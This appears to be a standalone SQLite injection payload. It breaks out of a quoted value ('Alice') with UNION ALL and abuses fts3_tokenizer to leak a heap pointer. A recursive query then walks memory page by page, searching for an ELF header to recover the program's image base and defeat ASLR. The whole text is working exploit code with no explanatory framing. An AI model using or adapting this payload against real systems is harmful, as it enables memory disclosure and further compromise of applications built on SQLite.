Alice' 

UNION ALL 

SELECT u64_leak, image_base, iter, NULL
FROM (
    WITH RECURSIVE
    seed AS (
        SELECT (
            ((instr('0123456789ABCDEF', substr(leak, -1, 1)) -1) * (1 << 0)) +
            ((instr('0123456789ABCDEF', substr(leak, -2, 1)) -1) * (1 << 4)) +
            ((instr('0123456789ABCDEF', substr(leak, -3, 1)) -1) * (1 << 8)) +
            ((instr('0123456789ABCDEF', substr(leak, -4, 1)) -1) * (1 << 12)) +
            ((instr('0123456789ABCDEF', substr(leak, -5, 1)) -1) * (1 << 16)) +
            ((instr('0123456789ABCDEF', substr(leak, -6, 1)) -1) * (1 << 20)) +
            ((instr('0123456789ABCDEF', substr(leak, -7, 1)) -1) * (1 << 24)) +
            ((instr('0123456789ABCDEF', substr(leak, -8, 1)) -1) * (1 << 28)) +
            ((instr('0123456789ABCDEF', substr(leak, -9, 1)) -1) * (1 << 32)) +
            ((instr('0123456789ABCDEF', substr(leak, -10, 1)) -1) * (1 << 36)) +
            ((instr('0123456789ABCDEF', substr(leak, -11, 1)) -1) * (1 << 40)) +
            ((instr('0123456789ABCDEF', substr(leak, -12, 1)) -1) * (1 << 44)) +
            ((instr('0123456789ABCDEF', substr(leak, -13, 1)) -1) * (1 << 48)) +
            ((instr('0123456789ABCDEF', substr(leak, -14, 1)) -1) * (1 << 52)) +
            ((instr('0123456789ABCDEF', substr(leak, -15, 1)) -1) * (1 << 56)) +
            ((instr('0123456789ABCDEF', substr(leak, -16, 1)) -1) * (1 << 60))
        ) as u64_leak
        FROM (
            SELECT (
                substr(hex_value, -2, 2)
                || substr(hex_value, -4, 2)
                || substr(hex_value, -6, 2)
                || substr(hex_value, -8, 2)
                || substr(hex_value, -10, 2)
                || substr(hex_value, -12, 2)
                || substr(hex_value, -14, 2)
                || substr(hex_value, -16, 2)
                ) AS leak
                FROM (
                    SELECT hex(fts3_tokenizer('simple')) AS hex_value
                ) as encoded
            ) as reversed
        ),
    
    memory_scanner(u64_leak, image_base, magic, extra, iter) AS (
        SELECT u64_leak, u64_leak, 0, NULL, 0 FROM seed

        UNION ALL

        SELECT 
            u64_leak, 
            image_base - 4096, 
            CASE WHEN (
                WITH RECURSIVE pack(i, n, result) AS (
                    SELECT 0, memory_scanner.image_base - 4096, X''

                    UNION ALL

                    SELECT i + 1, n >> 8,
                        CAST(result || CASE
                        WHEN (n & 255) < 128
                            THEN CAST(char(n & 255) AS BLOB)
                        ELSE substr(
                            X'808182838485868788898A8B8C8D8E8F909192939495969798999A9B9C9D9E9FA0A1A2A3A4A5A6A7A8A9AAABACADAEAFB0B1B2B3B4B5B6B7B8B9BABBBCBDBEBFC0C1C2C3C4C5C6C7C8C9CACBCCCDCECFD0D1D2D3D4D5D6D7D8D9DADBDCDDDEDFE0E1E2E3E4E5E6E7E8E9EAEBECEDEEEFF0F1F2F3F4F5F6F7F8F9FAFBFCFDFEFF',
                            (n & 255) - 127, 1
                        )
                        END AS BLOB)
                    FROM pack
                    WHERE i < 8
                )
                SELECT hex(fts3_tokenizer('simple', result)) FROM pack WHERE i = 8
            ) LIKE '7F454C46%' THEN 1 ELSE 0 END, 
            NULL, 
            iter + 1 -- the one difference
        FROM memory_scanner
        WHERE magic = 0 AND image_base > (u64_leak - 20971529)
    )
    SELECT u64_leak, image_base, iter FROM memory_scanner
)
